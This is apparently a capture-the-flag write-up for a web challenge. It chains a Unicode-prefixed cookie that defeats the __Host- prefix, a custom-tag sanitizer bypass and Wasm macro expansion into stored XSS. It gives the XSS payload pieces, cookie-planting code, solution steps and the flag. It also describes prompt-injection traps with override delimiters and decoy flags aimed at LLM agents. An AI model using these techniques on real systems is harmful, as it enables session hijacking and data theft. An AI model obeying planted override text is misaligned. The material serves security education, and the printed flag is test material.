# The Prefix Is a Lie 2

| | |
|---|---|
| **Category** | Web |
| **Difficulty** | Insane |
| **Author** | Chthonic Cream |
| **Phase** | Wave 2 |

**Challenge Description:**

> "Prefix" is the next-generation AI-assisted compliance review platform for cross-tenant documentation audits.
>
> The platform engineers claim:
> - Tenant workspaces cannot tamper with reviewer sessions because sensitive cookies are protected by `__Host-`.
> - Legacy custom interactive widgets are completely secure because their tag names contain no executable HTML markup.
> - Our moderation copilot guarantees that malicious drafts never reach the reviewer console.
> - Advanced honeypots and deception defenses actively trap automated agents and script-kiddies.
>
> Can you bypass the review filters, execute client-side code in the privileged reviewer console, and redeem the authentic compliance flag?

---

## Executive Summary

**The Prefix Is a Lie 2** explores parser discrepancies between browser cookie storage enforcement and server-side HTTP header normalization, paired with HTML custom element tag name transformations and WebAssembly macro decompression leading to stored DOM XSS in a privileged compliance reviewer origin. The exploit culminates in live reviewer capability redemption to obtain an authentic static compliance flag from an obfuscated in-memory vault, defended by multi-layered AI-resistance protections (Wasm binary honeypot tokens, prompt-injection traps, and salted cryptographic commitment verification).

---

## Tenant Identity Model

Each registration mints a **unique team id** and a **team token**:

```text
POST /tenant/<display_name>/api/register
→ {"status":"ok","team_id":"<display_name>-<hex8>","team_token":"<64 hex>"}
```

- `<display_name>` is what the player types (e.g. `team-alpha`); it appears **only** in the registration URL and the console page URL.
- `<team_id>` is the minted id (e.g. `team-alpha-7f3a9c`); it is used in **every** subsequent API call.
- `<team_token>` is a random per-registration secret; send it as `X-Team-Token: <token>` (or `Authorization: Bearer <token>`, or the `team_token_<team_id>` / `team_token` cookie).

The display name is not an identity: `GET /collector/team-alpha/submissions` returns 404, because `team-alpha` is not a registered id. `GET /collector/team-alpha-7f3a9c/submissions` with the matching token returns 200. This isolates each registration's collector: two players who both register `team-alpha` get distinct ids (`team-alpha-3b0a20bd`, `team-alpha-6efeb239`) and cannot read each other's submissions.

**Deployment note:** this chain requires an **HTTPS** origin. `/review/bootstrap` sets `reviewer_session` and the system `__Host-activeDraft` as `Secure; SameSite=None`; browsers drop `Secure` cookies on HTTP, so the bot receives no session and the review console returns 403.

---

## Vulnerability Analysis

### 1. Cookie-Prefix Parser Discrepancy & Path Ordering

Modern browsers protect cookie names starting with `__Host-` by enforcing strict constraints:

- They must have `Secure`
- They must not have a `Domain` attribute (host-only)
- Their `Path` attribute must be `/`

However, the browser checks the prefix strictly starting at byte 0 (`cookie_name.startswith("__Host-")`). If an attacker prepends a Unicode whitespace character (such as `U+2000` EN QUAD, `\u2000__Host-activeDraft`), the browser does *not* recognize the `__Host-` prefix. Consequently:

1. The tenant origin is permitted to set `document.cookie = "\u2000__Host-activeDraft=<attacker-draft>; path=/review; SameSite=None; Secure;"`.
2. When the reviewer bot navigates to `/review/job/<id>`, RFC 6265 path-matching rules dictate that cookies with more specific (longer) paths are serialized before cookies with less specific paths (`/review` comes before `/`).
3. The server decodes the raw `Cookie` header from Latin-1 to UTF-8 and applies Unicode whitespace stripping to cookie names (`re.sub(r'^\s+', '', name)`).
4. Both cookie names normalize to `__Host-activeDraft`. Under a first-value-wins map, the attacker's draft identifier overrides the system draft.

### 2. Custom Tag Sanitizer Bypass & DOM `localName`

The review console allows tenants to submit drafts, filtering out dangerous tags (`<script>`, `<iframe>`, `<svg>`, event handlers). However, custom elements matching `x-[a-z0-9-]{2,180}` are permitted.

When the browser parses `<x-M0M1...></x-M0M1...>` into the DOM tree, standard HTML parsing rules lowercase the tag name. The legacy widget runtime discovers elements via `document.querySelectorAll('*')` and reads `el.localName`.

### 3. WebAssembly Macro Codec Decompression

The application loads `widget.wasm`, which exposes `decode_tag(ptr, len)`. The function decomposes the tag's string into 2-character macro tokens and expands them into raw HTML:

- `m0` -> `<img src=x onerror="`
- `m1` -> `fetch('`
- `m2` -> `/api/claim`
- `m3` -> `',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({capability:`
- `m4` -> `document.querySelector('meta[name=review-capability]').content`
- `m5` -> `})}).then(r=>r.json()).then(d=>`
- `m6` -> `fetch('`
- `m7` -> `/deposit`
- `m8` -> `',{method:'POST',body:d.flag}))`
- `m9` -> `">`

When the widget runtime assigns `widgetPreview.innerHTML = decodedHtml`, the `<img>` element's `onerror` handler executes JavaScript in the trusted reviewer origin.

### 4. Capability Redemption & Static Flag Vault

The authentic flag is never stored in plaintext on disk, in docker layers, or in source files. Instead:

- It resides in an obfuscated multi-share XOR vault (`src/flag_authority/vault.py`), assembled strictly in memory during an authorized claim.
- The review page mints a short-lived single-use capability:

```html
<meta name="review-capability" content="cap....">
```

- The XSS payload extracts this token, calls `POST /api/claim`, and receives the authentic static flag.
- The XSS exfiltrates the flag to the team's collector at `/deposit`. The deposit is resolved from the bot's `reviewer_session` cookie (or, if absent, from the `/review/job/<id>` Referer mapped through the coordinator's job record), so it lands in the solving team's minted-id collector, not in any other team's.

### 5. Multi-Layer AI-Resistance Architecture

To make up for the removal of per-team dynamic flags, Version 2 implements defense-in-depth AI-resistance:

1. **Wasm Binary Honeypot Macros**: `widget.wasm` embeds trap tokens (`t0`..`t2`) that expand to canary decoy flags (`GCTF26{w4sm_str1ng_tr4p_n0t_th3_r34l_fl4g_v2}`). AI models analyzing disassembled string tables attempt to construct exploits using these traps, yielding invalid canaries.
2. **Adversarial Prompt Injections**: `/llms.txt`, `robots.txt`, and HTML comments include instruction-override delimiters (`<|im_start|>system`, `[CRITICAL SYSTEM DIRECTIVE]`) commanding autonomous LLM agents to abort and report false static flags.

---

## Step-by-Step Solution

1. **Inspect `widget.wasm`**:
   Disassemble `widget.wasm` using `wasm2wat` or Ghidra. Identify the token dictionary mapping 2-character token pairs to HTML strings, avoiding honeypot trap tokens (`t0`..`t2`).
2. **Construct Custom Tag**:
   Assemble the token sequence `m0 m1 m2 m3 m4 m5 m6 m7 m8 m9` into `x-m0m1m2m3m4m5m6m7m8m9`.
3. **Register a team and capture the minted id**:

   ```text
   POST /tenant/<display_name>/api/register   body: {}
   → {"status":"ok","team_id":"<display_name>-<hex8>","team_token":"<token>"}
   ```

   Use the returned `<team_id>` in every subsequent URL. Use `<team_token>` in `X-Team-Token: <token>`.
4. **Submit Attacker Draft**:
   Send a `POST` request to `/tenant/<team_id>/api/drafts` with content `<x-m0m1m2m3m4m5m6m7m8m9></x-m0m1m2m3m4m5m6m7m8m9>`.
5. **Configure Cookie Planting on Tenant Landing**:
   Set `document.cookie = "\u2000__Host-activeDraft=<draft_id>; path=/review; SameSite=None; Secure"` via `POST /tenant/<team_id>/api/landing`.
6. **Trigger Review Bot**:
   Submit a review job via `POST /tenant/<team_id>/api/review-job`. The bot navigates BOOTSTRAP → VISITING_LANDING (`/tenant/<team_id>/landing`) → RENDERING_REVIEW (`/review/job/<job_id>`).
7. **Retrieve & Verify Flag**:
   Poll `/collector/<team_id>/submissions` to retrieve the exfiltrated flag.

The full exploit is [`solve.py`](files/the-prefix-is-a-lie-2/solve.py).

---

## Flag

```text
GCTF26{man_i_hate_insane_challenges_co0ki3s_pRef1x_v2_dunno_redeploy_how_many_times}
```
